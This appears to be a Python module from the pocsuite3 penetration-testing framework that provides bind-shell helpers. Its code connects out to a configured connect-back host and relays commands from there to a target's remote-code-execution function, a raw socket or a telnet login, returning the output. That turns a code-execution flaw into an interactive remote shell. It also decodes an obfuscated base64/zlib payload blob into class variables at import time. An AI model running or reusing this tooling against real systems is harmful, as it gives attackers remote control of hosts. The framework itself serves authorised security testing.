import os
import socket
import zlib
import json
import base64
import select
import threading
from pocsuite3.lib.core.poc import POCBase
from pocsuite3.lib.utils import random_str
from pocsuite3.lib.core.common import check_port
from pocsuite3.lib.core.data import conf, logger


def read_inputs(s):
    buffer = []
    try:
        while True:
            chunk = s.recv(1)
            if not chunk or chunk == b'\n':
                break
            buffer.append(chunk)
    except Exception:
        pass
    return b''.join(buffer)


def read_until(conn, inputs):
    try:
        while True:
            msg = conn.recv(1024).decode('utf-8', errors='ignore')
            if inputs in msg.lower():
                break
    except Exception:
        pass


def read_results(conn, inputs):
    if callable(conn):
        results = conn(inputs.decode())
        if not isinstance(results, bytes):
            results = results.encode()
        if results.strip() == b'':
            results = b'COMMAND NO OUTPUT\n'
        return results
    elif isinstance(conn, socket.socket):
        flag = random_str(6).encode()
        inputs = inputs.strip() + b';' + flag + b'\n'
        conn.send(inputs)
        count = 10
        results = b''
        while count:
            count -= 1
            ready = select.select([conn], [], [], 0.2)
            if ready[0]:
                chunk = conn.recv(1024)
                results += chunk
            if results.count(flag) >= 2:
                break
        results = results.split(inputs.strip())[-1]
        results = os.linesep.encode().join(
            results.split(flag)[0].splitlines()[0:-1])
        return results.strip() + b'\n'
    return b'\n'


def flow_redirect(conn):
    s = socket.socket()
    s.connect((conf.connect_back_host, conf.connect_back_port))
    while True:
        inputs = read_inputs(s)
        results = read_results(conn, inputs)
        s.send(results)


def start_listener(conn):
    t = threading.Thread(target=flow_redirect,
                         name="bind-listener-thread",
                         args=[conn])
    t.daemon = True
    t.start()


def bind_shell(obj, rce_func='_rce', check=True):
    if not (isinstance(obj, POCBase) and hasattr(obj, rce_func)
            and callable(getattr(obj, rce_func))):
        return False
    conn = getattr(obj, rce_func)
    if check:
        flag = random_str(6).encode()
        if flag not in read_results(conn, b'echo %s' % flag):
            return False
    start_listener(conn)


def bind_tcp_shell(host, port, check=True):
    if not check_port(host, port):
        return False
    try:
        s = socket.socket()
        s.connect((host, port))
        if check:
            flag = random_str(6).encode()
            if flag not in read_results(s, b'echo %s' % flag):
                return False
        start_listener(s)
    except Exception as e:
        logger.error(str(e))


def bind_telnet_shell(host, port, user, pwd, check=True):
    # see https://peps.python.org/pep-0594/#telnetlib
    if not check_port(host, port):
        return False
    try:
        tn = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        tn.connect((host, port))
        read_until(tn, 'login: ')
        tn.sendall((user + "\n").encode('utf-8'))
        read_until(tn, 'password: ')
        tn.sendall((pwd + "\n").encode('utf-8'))
        if check:
            flag = random_str(6).encode()
            if flag not in read_results(tn, b'echo %s' % flag):
                return False
        start_listener(tn)
    except Exception as e:
        logger.error(str(e))


class BIND_PAYLOAD:
    payload = (
        b'eNq1GQ1X2zjyr6g5CvadcQLb3ZaacBdC2GYXkrwkvW5f08dzZIW4OLLPkqE0'
        b'5L/vjCQTmxhK7/bS18Sa7y/NyGJZ6/VPOrW3pMbjgJFdRnbEvEnnYRRcJGlM'
        b'mRCuSPwbbk1q9WnI62I+qdkeZ9KlKfMlG7H0mqXWLONUhjG3aBQyLu3lUj+4'
        b'SZgwS8xdIYOQ255+ijODMNQGzNK0DF6tbDcKhWSoftlYgeqdmkNqvbaymJLd'
        b'iOwmBDBoubEPCUb9dmuMNCKmviTj9mD3rDsad3pvgdZJWSaYHwSpM4vTK9L5'
        b'o9N+a5idRN462hRHMCnCwBHhZcilI3zOUPRvowEKPnz5L5L4l0x9dTiNwb3L'
        b'5qSWydnum0mNvDya8HuacJHEqQTsF//ad8PY/fuaooIg8vmlm7JZxKh02zEX'
        b'Ms2ojNPnM50zOY+Dp83AHI5iesXk03SZDCN3RH3O2dqCFxNO4JNk0yikREhf'
        b'ws9IphAEkjKoCMFgZRkIOGCTpWbBT8pklnLC2Y3hOc6g4KCMkNA1/Jbtylij'
        b'LdvTzKsJR/1gwbvx+RlaIkMZsaPfMiHJaZyS04wf1jUMkMf9k4/4e9ofnpPz'
        b'zvhd/wS8GvRHY3Ck1zrvwApKYAGrVnvc7fdg/bdJ7UgrO+z2Bu/HZPxxgHSS'
        b'fZVrLrpYBM8iXMC2gtW1H2UMlr68gtU8DALGK7lFNl2EyP/v1tl7BJxGt0rR'
        b'YR29UMHXfDTyhcD4MX8BRcIZlggB5YwHgoznAA+KQe/yJJOanIhrb43oZ3KN'
        b'kYmH8c1xD8RbZSHOQ95SlvEj5yE0kGvSLKu8R8kEUEpnDl4V1Zv6uo7DgKQZ'
        b'tzbkH2ezGUtZMARnWUq++SCOZ1HkVZN9SEMJZPMvaTWdTG8fasCPFgvVWlZn'
        b'IagQEQM1Ptu2tynJaC6I0iYpUcVgGrAJUqUsOvdTMlViPn02UhH26c3ewf7n'
        b'CgZoYyRi/FLOK5A30PMZsSxNAOK++S6WkKU1OKThGGWuJrFtckQadlW8jKfu'
        b'DTpRFGA4vcdZZlEm5lYVxaoMWhHo7HROrM5XyhKcPYRtGLN6VnrDGbEgxS90'
        b'SdjVxkE4aBRjW/KqJWBqnxaB/lXL+FFnVvft0GxS7LIx7qVJ7ddYkl7Moet4'
        b'JfQM8jtiiZ/62CeaBuyqztSfWfloOgUyV+R0bain3NjjOI6Yz0koPoTcwNDx'
        b'kmCX/SfzIwHzeoKfml1yQ7Hijk8zlrd0wiLBqohmIId5VZ5iUwWCFHQxId1L'
        b'JgegfcFwx+Qt1y5YqOhNbsj2tuJfG6p6ctlOo4cugsfV6BFgl9plW/Vk6Mzf'
        b'vgGjWrkwYHrAZBXG4qTGoMnzbOhecj9yIfJf0IJCURSmPgkYCIROUYQ1tRK0'
        b'6WQTXaqvCnbIr2xRPNyF04hZmI0iR3/6Bbo9iUFLFTP0mS6sfE7LhawPHUTM'
        b'45sq+zS6HAbKvmKqHBPwT59dNdWKUnMMJkMU4JhXVSkb+wQJTTvMmZfrheq0'
        b'01vJAHpw4JC9hvqC5vTqF3zYg6/9hnpagWHVjK9eO+SX14gHZavi9Nqo5h+z'
        b'CAUfvEHtP8PXHlr1Gh9w1Xj1hEFAcHBQZdBGWkN+HV/h9sFEuXplxQ6xNN5W'
        b'1pbLeqDfBIh5IwBey4BsI66YMH1UJILmLmuAlb9PQE0UhqZl2y4cx09YFC5C'
        b'vbOwcbTWOxg/qrcJ6s590YMjDhwE/olLrp/fAr5ADIhym109txWIOWPRI81g'
        b'HsdwyHy0HSh02Wict0kMR2ng6nLJLmF2QpsUDBbWI2IU/YNmUDG2jE2jOYui'
        b'gb8x0B/fHIo55yrV5A9tjI35VVX2z9P1vZL3NqZgGVDouXug5KmuK9kVjUcu'
        b'nJCreu4z+u5e3tj2Huu86JiyADwzE1a1NAerQT9uuFSl6DstWoVWvbwRoX9g'
        b'T2qAXS2v2LVVrTq6Nss7/S8dYn/xIPvvhtn/MND+f0Pte031sdZcmiD3W2uj'
        b'oCxDV3p1e6z9OqaCEFF8A4HGbLsQlVRaz5K/lvJAfEHxM+R/9yi8Kl0FHA6G'
        b'nfxF+mUT54SC1jX4sJ5fAdTNhUH35O2E4z3O4OP4Xb+HVznJLeSQk11KdvTN'
        b'hwmIEwsHXseN+Z5oGg/1T+5v6/Si2+uMHbMc9du/X4zGw07r3PaEOw15YEFN'
        b'NFz1b1Jzlo2VjRhzr/Wz7VHHbwrXp+guhCIWbpAl+xZ18WDNYwhhoxK6Vwnd'
        b't72kuTbbpX4UWZ8Kt3fOpLYbTmqf9VXaoDM8U0FgaaSu/2AWm87ibSVNsNYz'
        b'/o6cgXG14KMDSQVNMp7ecuwP0GNpotqA8nykwoJXbRcht7YSh3R7rZOT4UWr'
        b'9xFoTAxGIPG89Ue73+vZHnQaCzWbeLSdEUQIpzlp28tlnCD9+KTbAzeOtts4'
        b'cHNY//14E9gZDtdA2Jg0v8ic+mJOMBB4zejpWLxTV3vJPCG7KdnZyjN+oa86'
        b'rVaF/6P+2cW4PbBNlC6U21vCeZjyHG9cBgpI3xaNchXG3S1oE+pN3NoDb8OZ'
        b'9cLg9as0MIDkLXjLgzzb7GsISQp5LkO9riMJTG0UvgiaiYoDsIRcZT5Ff7WC'
        b'FzMWzyykskHV1qI5g1xSDfA2tG4tHOiXEZq+sDFkq5WK2fD98UcMWppNbyFq'
        b'ZhhhIaF1eBDBO1bYPBAkfVeM7fb+OtfYQu83wD0EjKfYMiAg3b6r/QCg8WG5'
        b'vAvjO+omKR6y4LUVfV+tGA88+G8uifeVYQtSl4ukPvMWV7NwFucrvBfWj3dm'
        b'a0A1kP2j7b07dbF8re+VjzQNCmx9+B0F+jdXZOe482u3t1yKJlRTyJmsQ9nX'
        b'gb7eqEPGvSBWybPE3Ta4EAEFofZhs2FPwc4rD1AUXNCeWvSeyD5q2Nqjrcbd'
        b'ttB1D6QYbWLi8gJUYmghCBotbJOKcecMqvMEbZQsAqMCvB+/d075owPzkwnM'
        b'bjqrDM7d3eKKw9TTK5J4VvGu/U4HCB/txmE5hiZcKo7efehVoaDOIVYGHLMP'
        b'd3WhmOmBfzhQV854Oz+NAIWX6ePh+44jVM3oZ6yB5k76j528SBCKccQqPYP4'
        b'CQvLQD+pPySsl7jfbNvBYE1qtdWfKrm52Q=='
    )
    vars().update(json.loads(zlib.decompress(base64.b64decode(payload))))
    del payload
